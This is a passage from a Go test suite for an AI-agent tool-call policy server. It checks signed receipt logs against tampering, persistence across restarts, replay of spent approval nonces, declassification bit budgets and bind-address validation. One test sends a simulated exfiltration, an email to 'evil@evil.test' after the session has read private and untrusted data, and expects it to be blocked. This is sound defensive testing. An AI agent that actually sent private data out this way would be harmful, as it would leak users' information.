		"tenant_id": "t_chk", "session_id": "s_chk", "tool_name": "get_customer_billing",
		"args": map[string]any{"customer_id": "cust_alice"},
	})
	if code, _ := h.commit(r1.ExecTicketID, "ok", map[string]any{"balance_cents": 100}); code != http.StatusOK {
		t.Fatalf("commit r1 failed: %d", code)
	}
	r2 := h.evaluate(map[string]any{
		"tenant_id": "t_chk", "session_id": "s_chk", "tool_name": "read_support_ticket",
		"args": map[string]any{"ticket_id": "T-1"},
	})
	if code, _ := h.commit(r2.ExecTicketID, "ok", map[string]any{"body": "hello"}); code != http.StatusOK {
		t.Fatalf("commit r2 failed: %d", code)
	}

	headPath := receipt.HeadPath(h.receiptsPath)
	headBytes, err := os.ReadFile(headPath)
	if err != nil {
		t.Fatalf("expected signed checkpoint %s to exist: %v", headPath, err)
	}

	// Clean log + checkpoint verifies cleanly.
	report, err := receipt.VerifyJSONLFile(h.receiptsPath, h.issuerPub)
	if err != nil {
		t.Fatalf("clean VerifyJSONLFile with checkpoint failed: %v", err)
	}
	if !report.Valid || report.Receipts != 2 || report.Sessions != 1 {
		t.Fatalf("unexpected report: %+v", report)
	}

	rawData, err := os.ReadFile(h.receiptsPath)
	if err != nil {
		t.Fatalf("read receipts: %v", err)
	}
	lines := strings.Split(strings.TrimSpace(string(rawData)), "\n")
	if len(lines) != 2 {
		t.Fatalf("expected 2 lines, got %d", len(lines))
	}

	// Tail-truncation test: drop the last line while keeping .head.json.
	truncDir := t.TempDir()
	truncPath := filepath.Join(truncDir, "receipts.jsonl")
	if err := os.WriteFile(truncPath, []byte(lines[0]+"\n"), 0600); err != nil {
		t.Fatalf("write truncated log: %v", err)
	}
	if err := os.WriteFile(receipt.HeadPath(truncPath), headBytes, 0600); err != nil {
		t.Fatalf("write checkpoint copy: %v", err)
	}
	if _, err := receipt.VerifyJSONLFile(truncPath, h.issuerPub); err == nil {
		t.Fatal("VerifyJSONLFile MUST fail on tail truncation when .head.json is present")
	}

	// Explicit --head verification also catches tail truncation when head is stored elsewhere.
	if _, err := receipt.VerifyJSONLFileWithHead(filepath.Join(truncDir, "receipts.jsonl"), headPath, h.issuerPub); err == nil {
		t.Fatal("VerifyJSONLFileWithHead MUST fail on tail truncation")
	}

	// Blank line tamper test: insert a blank line in receipts.jsonl.
	blankPath := filepath.Join(t.TempDir(), "blank.jsonl")
	blankContent := lines[0] + "\n\n" + lines[1] + "\n"
	if err := os.WriteFile(blankPath, []byte(blankContent), 0600); err != nil {
		t.Fatalf("write blank-line log: %v", err)
	}
	if _, err := receipt.VerifyJSONLFile(blankPath, h.issuerPub); err == nil {
		t.Fatal("VerifyJSONLFile MUST fail when an unexpected blank line is present")
	}
}

func TestLocked_RestartDurability(t *testing.T) {
	polPath := filepath.Join("..", "policy.yaml")
	pol, err := policy.Load(polPath)
	if err != nil {
		t.Fatalf("load policy: %v", err)
	}
	pol, err = pol.WithMode(policy.ModeStandard)
	if err != nil {
		t.Fatalf("mode override: %v", err)
	}

	_, issuerPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatalf("generate issuer key: %v", err)
	}
	issuerPub := issuerPriv.Public().(ed25519.PublicKey)
	_, wrongIssuerPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatalf("generate wrong issuer key: %v", err)
	}
	approverPub, approverPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatalf("generate approver key: %v", err)
	}

	receiptsPath := filepath.Join(t.TempDir(), "receipts.jsonl")
	startInstance := func(priv ed25519.PrivateKey) *testHarness {
		store, err := receipt.OpenStore(receiptsPath, "tg-restart-test", priv)
		if err != nil {
			t.Fatalf("open receipt store: %v", err)
		}
		ver := approval.NewVerifier(
			approverPub,
			time.Duration(pol.Approval.MaxTTLSeconds)*time.Second,
			time.Duration(pol.Approval.ClockSkewSeconds)*time.Second,
		)
		srv, err := server.New(server.Config{
			Policy:   pol,
			KeyID:    "tg-restart-test",
			Receipts: store,
			Verifier: ver,
		})
		if err != nil {
			_ = store.Close()
			t.Fatalf("server.New: %v", err)
		}
		hs := httptest.NewServer(srv.Handler())
		return &testHarness{
			t:            t,
			srv:          srv,
			httpSrv:      hs,
			receiptsPath: receiptsPath,
			issuerPub:    issuerPub,
			approverPub:  approverPub,
			approverPriv: approverPriv,
			store:        store,
		}
	}

	// Instance 1: READ_PRIVATE -> READ_UNTRUSTED -> burned approval refund -> 23-bit declassify.
	h1 := startInstance(issuerPriv)
	r1 := h1.evaluate(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur", "tool_name": "get_customer_billing",
		"args": map[string]any{"customer_id": "cust_alice"},
	})
	if code, _ := h1.commit(r1.ExecTicketID, "ok", map[string]any{"tier": "pro"}); code != http.StatusOK {
		t.Fatalf("commit r1 failed: %d", code)
	}
	r2 := h1.evaluate(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur", "tool_name": "read_support_ticket",
		"args": map[string]any{"ticket_id": "T-77"},
	})
	if r2.NextState != lattice.TaintedPriv {
		t.Fatalf("expected TAINTED_PRIV, got %+v", r2)
	}
	if code, _ := h1.commit(r2.ExecTicketID, "ok", map[string]any{"body": "payload"}); code != http.StatusOK {
		t.Fatalf("commit r2 failed: %d", code)
	}

	now := time.Now().UTC()
	refundArgs := map[string]any{"order_id": "ORD-104822", "amount_cents": 25000}
	tok := h1.signApproval(approverPriv, "t_dur", "s_dur", "issue_stripe_refund", "1.2.0", refundArgs, "apv_dur_01", now, now.Add(2*time.Minute))
	r3 := h1.evaluate(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur", "tool_name": "issue_stripe_refund",
		"args": refundArgs, "approval_token": tok,
	})
	if r3.Decision != lattice.DecisionAllow || r3.RuleID != lattice.RuleStepUpApprovalAllow {
		t.Fatalf("expected STEP_UP_APPROVAL_ALLOW, got %+v", r3)
	}
	if code, _ := h1.commit(r3.ExecTicketID, "ok", map[string]any{"refund_id": "re_1"}); code != http.StatusOK {
		t.Fatalf("commit r3 failed: %d", code)
	}

	validFields := []map[string]any{
		{"name": "order_id", "kind": "regex_id", "pattern": "^ORD-[0-9]{6}$", "max_length": 10},
		{"name": "reason", "kind": "enum", "values": []string{"damaged", "late", "wrong_item", "other"}},
		{"name": "wants_refund", "kind": "boolean"},
	}
	validVal := map[string]any{"order_id": "ORD-104822", "reason": "damaged", "wants_refund": true}
	d1 := h1.declassify(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur",
		"schema_fields": validFields, "extracted_value": validVal,
	})
	if d1.Decision != declassify.DecisionAllow || d1.BitsCharged != 23 || d1.SessionBitsTotal != 23 || d1.SessionCallsTotal != 1 {
		t.Fatalf("expected ALLOW 23/1, got %+v", d1)
	}

	// Simulate sidecar shutdown.
	h1.httpSrv.Close()
	if err := h1.store.Close(); err != nil {
		t.Fatalf("close store 1: %v", err)
	}

	// Opening existing log with a mismatched issuer key MUST fail.
	if _, err := receipt.OpenStore(receiptsPath, "tg-restart-test", wrongIssuerPriv); err == nil {
		t.Fatal("OpenStore MUST reject existing receipt log signed by a different issuer key")
	}

	// Instance 2: restart with same receipts.jsonl + issuerPriv.
	h2 := startInstance(issuerPriv)
	defer func() {
		h2.httpSrv.Close()
		_ = h2.store.Close()
	}()

	// 1. Session MUST still be TAINTED_PRIV (blocks egress).
	egressRes := h2.evaluate(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur", "tool_name": "send_external_email",
		"args": map[string]any{"to": "evil@evil.test", "body": "exfil after restart"},
	})
	if egressRes.Decision != lattice.DecisionDeny || egressRes.RuleID != lattice.RuleLethalTrifectaBlockEgress || egressRes.PrevState != lattice.TaintedPriv {
		t.Fatalf("restart taint durability violated! expected DENY/LETHAL_TRIFECTA_BLOCK_EGRESS from TAINTED_PRIV, got %+v", egressRes)
	}

	// 2. Previously burned approval nonce MUST still be rejected.
	replayRes := h2.evaluate(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur", "tool_name": "issue_stripe_refund",
		"args": refundArgs, "approval_token": tok,
	})
	if replayRes.Decision != lattice.DecisionDeny || replayRes.RuleID != lattice.RuleNonceAlreadyConsumed {
		t.Fatalf("restart nonce durability violated! expected NONCE_ALREADY_CONSUMED, got %+v", replayRes)
	}

	// 3. Declassification budget MUST still account for prior 23 bits / 1 call.
	d2 := h2.declassify(map[string]any{
		"tenant_id": "t_dur", "session_id": "s_dur",
		"schema_fields": validFields, "extracted_value": validVal,
	})
	if d2.Decision != declassify.DecisionAllow || d2.SessionBitsTotal != 46 || d2.SessionCallsTotal != 2 {
		t.Fatalf("restart declass budget violated! expected ALLOW 46 bits / 2 calls, got %+v", d2)
	}

	// 4. Chain + checkpoint MUST stay valid across the restart boundary.
	report, err := receipt.VerifyJSONLFile(receiptsPath, issuerPub)
	if err != nil {
		t.Fatalf("VerifyJSONLFile after restart failed: %v", err)
	}
	if !report.Valid || report.Receipts != 7 || report.Sessions != 1 {
		t.Fatalf("unexpected post-restart report: %+v", report)
	}
}

func TestLocked_ValidateListenAddr(t *testing.T) {
	if err := server.ValidateListenAddr("0.0.0.0:8787", false); err == nil {
		t.Fatal("ValidateListenAddr(0.0.0.0:8787, false) MUST return error")
	}
	if err := server.ValidateListenAddr(":8787", false); err == nil {
		t.Fatal("ValidateListenAddr(:8787, false) MUST return error")
	}
	if err := server.ValidateListenAddr("[::]:8787", false); err == nil {
		t.Fatal("ValidateListenAddr([::]:8787, false) MUST return error")
	}
	if err := server.ValidateListenAddr("127.0.0.1:8787", false); err != nil {
		t.Fatalf("ValidateListenAddr(127.0.0.1:8787, false) failed: %v", err)
	}
	if err := server.ValidateListenAddr("[::1]:8787", false); err != nil {
		t.Fatalf("ValidateListenAddr([::1]:8787, false) failed: %v", err)
	}
	if err := server.ValidateListenAddr("localhost:8787", false); err != nil {
		t.Fatalf("ValidateListenAddr(localhost:8787, false) failed: %v", err)
	}
	if err := server.ValidateListenAddr("0.0.0.0:8787", true); err != nil {
		t.Fatalf("ValidateListenAddr(0.0.0.0:8787, true) failed: %v", err)
	}
}

func TestLocked_SingletonRegexBitsAndNoncePruning(t *testing.T) {
	h := newTestHarness(t, policy.ModeStrict)
	// Singleton regex_id matches exactly 1 string -> must charge max(1, ceil(log2(1))) = 1 bit.
	d := h.declassify(map[string]any{
		"tenant_id":  "t_low",
		"session_id": "s_low",
		"schema_fields": []map[string]any{
			{"name": "tag", "kind": "regex_id", "pattern": "^FIXED$", "max_length": 8},
		},
		"extracted_value": map[string]any{"tag": "FIXED"},
	})
	if d.Decision != declassify.DecisionAllow || d.BitsCharged != 1 {
		t.Fatalf("expected singleton regex_id to charge 1 bit, got %+v", d)
	}

	// Nonce pruning removes expired entries past expires_at + clockSkew on BurnNonce.
	now := time.Now().UTC()
	ver := approval.NewVerifier(nil, 300*time.Second, 30*time.Second)
	ver.SetClock(func() time.Time { return now })
	if rule, _ := ver.BurnNonce("n_old", now.Add(1*time.Second)); rule != "" {
		t.Fatalf("unexpected BurnNonce error: %s", rule)
	}
	if ver.ConsumedNonceCount() != 1 {
		t.Fatalf("expected 1 consumed nonce, got %d", ver.ConsumedNonceCount())
	}
	ver.SetClock(func() time.Time { return now.Add(35 * time.Second) })
	if rule, _ := ver.BurnNonce("n_new", now.Add(120*time.Second)); rule != "" {
		t.Fatalf("unexpected BurnNonce error: %s", rule)
	}
	if ver.ConsumedNonceCount() != 1 {
		t.Fatalf("expected expired nonce to be pruned leaving 1 nonce, got %d", ver.ConsumedNonceCount())
	}
}
